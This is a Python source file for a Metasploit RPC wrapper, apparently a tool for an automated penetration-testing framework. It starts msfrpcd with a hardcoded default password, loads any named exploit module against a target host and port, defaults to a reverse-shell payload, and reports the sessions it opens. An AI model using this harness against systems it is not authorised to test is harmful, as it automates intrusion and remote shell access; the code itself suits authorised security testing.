from pymetasploit3.msfrpc import MsfRpcClient
import time
import logging
import subprocess
import socket
from src.tools.base import Tool, ToolResult

class MetasploitTool(Tool):
    """Metasploit framework RPC wrapper"""
    
    def __init__(self, rpc_host: str = '127.0.0.1', rpc_port: int = 55553,
                 rpc_password: str = 'msf', timeout: int = 60):
        super().__init__(name="metasploit_exploit", description="Metasploit exploitation tool")
        self.rpc_host = rpc_host
        self.rpc_port = rpc_port
        self.rpc_password = rpc_password
        self.timeout = timeout
        self.client = None
        self.logger = logging.getLogger(__name__)
    
    def _check_service_running(self) -> bool:
        """Check if Metasploit RPC service is running"""
        try:
            # Check if port is listening
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(5)
            result = sock.connect_ex((self.rpc_host, self.rpc_port))
            sock.close()
            return result == 0
        except Exception as e:
            self.logger.debug(f"Port check failed: {e}")
            return False
    
    def _start_rpc_service(self) -> bool:
        """Start Metasploit RPC service"""
        try:
            self.logger.info("Starting Metasploit RPC service...")
            
            # Check if msfrpcd is available
            check_cmd = ["which", "msfrpcd"]
            result = subprocess.run(check_cmd, capture_output=True, text=True)
            if result.returncode != 0:
                self.logger.error("msfrpcd not found. Install Metasploit Framework.")
                return False
            
            # Start msfrpcd in background
            start_cmd = [
                "msfrpcd",
                "-U", "msf",
                "-P", self.rpc_password,
                "-a", self.rpc_host,
                "-p", str(self.rpc_port),
                "-S"  # Run in background
            ]
            
            self.logger.info(f"Executing: {' '.join(start_cmd)}")
            process = subprocess.Popen(
                start_cmd,
                stdout=subprocess.PIPE,
                stderr=subprocess.PIPE,
                text=True
            )
            
            # Wait a bit for service to start
            time.sleep(5)
            
            # Check if service started successfully
            if self._check_service_running():
                self.logger.info("Metasploit RPC service started successfully")
                return True
            else:
                self.logger.error("Failed to start Metasploit RPC service")
                # Check for errors (non-blocking)
                try:
                    stdout, stderr = process.communicate(timeout=2)
                    if stderr:
                        self.logger.error(f"RPC start error: {stderr}")
                except subprocess.TimeoutExpired:
                    self.logger.warning("RPC start process still running (expected for daemon)")
                    process.terminate()
                return False
                
        except Exception as e:
            self.logger.error(f"Failed to start Metasploit RPC: {e}")
            return False
    
    def _ensure_service_running(self) -> bool:
        """Ensure Metasploit RPC service is running, start if needed"""
        if self._check_service_running():
            self.logger.debug("Metasploit RPC service already running")
            return True
        
        self.logger.warning("Metasploit RPC service not running, attempting to start...")
        return self._start_rpc_service()
    
    def _connect(self):
        """Establish RPC connection"""
        if self.client is None:
            try:
                # Ensure service is running before connecting
                if not self._ensure_service_running():
                    raise RuntimeError("Failed to start Metasploit RPC service")
                
                self.client = MsfRpcClient(
                    self.rpc_password,
                    server=self.rpc_host,
                    port=self.rpc_port
                )
                self.logger.info("Connected to Metasploit RPC")
            except Exception as e:
                self.logger.error(f"Failed to connect to Metasploit: {e}")
                raise
    
    def execute(self, **kwargs) -> ToolResult:
        """
        Execute Metasploit exploit
        
        Params:
            module: Exploit module path (e.g., exploit/multi/http/struts2_content_type_ognl)
            target: Target IP
            port: Target port
            payload: Payload to use (optional, defaults to generic/shell_reverse_tcp)
            lhost: Local host for reverse shell (optional)
            lport: Local port for reverse shell (optional)
        
        Returns:
            ToolResult with session info or error
        """
        start_time = time.time()
        params = kwargs
        
        if not self.validate_params(**params):
            return ToolResult(
                success=False,
                output="",
                error="Invalid parameters: module, target, port required",
                metadata={
                    "execution_time": 0,
                    "tool_name": "metasploit_exploit"
                }
            )
        
        try:
            # Ensure service is running before execution
            if not self._ensure_service_running():
                return ToolResult(
                    success=False,
                    output="",
                    error="Metasploit RPC service is not available",
                    metadata={
                        "execution_time": 0,
                        "service_running": False,
                        "tool_name": "metasploit_exploit"
                    }
                )
            
            self._connect()
            
            if not self.client:
                return ToolResult(
                    success=False,
                    output="",
                    error="Failed to establish Metasploit RPC connection",
                    metadata={
                        "execution_time": 0,
                        "tool_name": "metasploit_exploit"
                    }
                )
            
            module_path = params['module']
            target = params['target']
            port = params['port']
            payload = params.get('payload', 'generic/shell_reverse_tcp')
            
            # Load exploit module
            exploit = self.client.modules.use('exploit', module_path)
            
            # Set required options
            exploit['RHOSTS'] = target
            exploit['RPORT'] = int(port)
            
            # Set payload if supported by the module
            try:
                exploit['PAYLOAD'] = payload
            except Exception as payload_error:
                self.logger.warning(f"Could not set PAYLOAD option: {payload_error}")
                # Continue without payload - some exploit modules don't support this option
            
            # Set payload options
            if 'lhost' in params:
                exploit['LHOST'] = params['lhost']
            if 'lport' in params:
                exploit['LPORT'] = params['lport']
            
            self.logger.info(f"Executing exploit: {module_path} against {target}:{port}")
            
            # Execute exploit and capture more details
            self.logger.info(f"Starting exploit execution...")
            result = exploit.execute()
            
            # Capture immediate exploit result details
            exploit_result_info = f"Exploit result: {result}\n"
            
            # Wait for session establishment
            self.logger.info("Waiting for session establishment...")
            time.sleep(10)
            
            # Check for sessions
            sessions = self.client.sessions.list
            session_count = len(sessions)
            
            execution_time = time.time() - start_time
            
            output = f"Exploit executed. Sessions: {session_count}\n"
            output += exploit_result_info
            if session_count > 0:
                output += f"Session IDs: {list(sessions.keys())}\n"
            
            # Add detailed execution info for reporting
            output += f"\n=== METASPLOIT EXECUTION DETAILS ===\n"
            output += f"Target: {target}:{port}\n"
            output += f"Module: {module_path}\n"
            output += f"Payload: {payload}\n"
            output += f"Parameters: {params}\n"
            output += f"Commands:\n"
            output += f"  msfconsole -x \"use {module_path}\"\n"
            output += f"  set RHOSTS {target}\n"
            output += f"  set RPORT {port}\n"
            output += f"  set PAYLOAD {payload}\n"
            output += f"  exploit\n"
            
            return ToolResult(
                success=session_count > 0,
                output=output,
                error=None if session_count > 0 else "No session established",
                metadata={
                    "execution_time": execution_time,
                    "tool_name": "metasploit_exploit"
                }
            )
        
        except Exception as e:
            self.logger.error(f"Metasploit exploit failed: {e}")
            return ToolResult(
                success=False,
                output="",
                error=str(e),
                metadata={
                    "execution_time": time.time() - start_time,
                    "tool_name": "metasploit_exploit"
                }
            )
    
    def validate_params(self, **kwargs) -> bool:
        """Validate required parameters"""
        params = kwargs
        required = ['module', 'target', 'port']
        return all(param in params for param in required)
    
    def check_availability(self) -> ToolResult:
        """Check if Metasploit service is available and ready"""
        try:
            if not self._ensure_service_running():
                return ToolResult(
                    success=False,
                    output="",
                    error="Metasploit RPC service is not running and could not be started",
                    metadata={
                        "service_running": False,
                        "tool_name": "metasploit_exploit"
                    }
                )
            
            # Test connection
            self._connect()
            if self.client and hasattr(self.client, 'modules'):
                return ToolResult(
                    success=True,
                    output="Metasploit RPC service is running and accessible",
                    error=None,
                    metadata={
                        "service_running": True,
                        "rpc_host": self.rpc_host,
                        "rpc_port": self.rpc_port,
                        "tool_name": "metasploit_exploit"
                    }
                )
            else:
                return ToolResult(
                    success=False,
                    output="",
                    error="Connected to RPC but client initialization failed",
                    metadata={
                        "service_running": True,
                        "client_initialized": False,
                        "tool_name": "metasploit_exploit"
                    }
                )
                
        except Exception as e:
            return ToolResult(
                success=False,
                output="",
                error=f"Metasploit availability check failed: {str(e)}",
metadata={
                        "service_running": False,
                        "tool_name": "metasploit_exploit"
                    }
            )
    
    def check_module(self, module_path: str) -> bool:
        """Check if module exists (for dry-run validation)"""
        try:
            self._connect()
            # Try to load module
            if self.client and hasattr(self.client, 'modules'):
                self.client.modules.use('exploit', module_path)
                return True
            else:
                self.logger.warning("Cannot check module - client not properly initialized")
                return False
        except Exception:
            return False
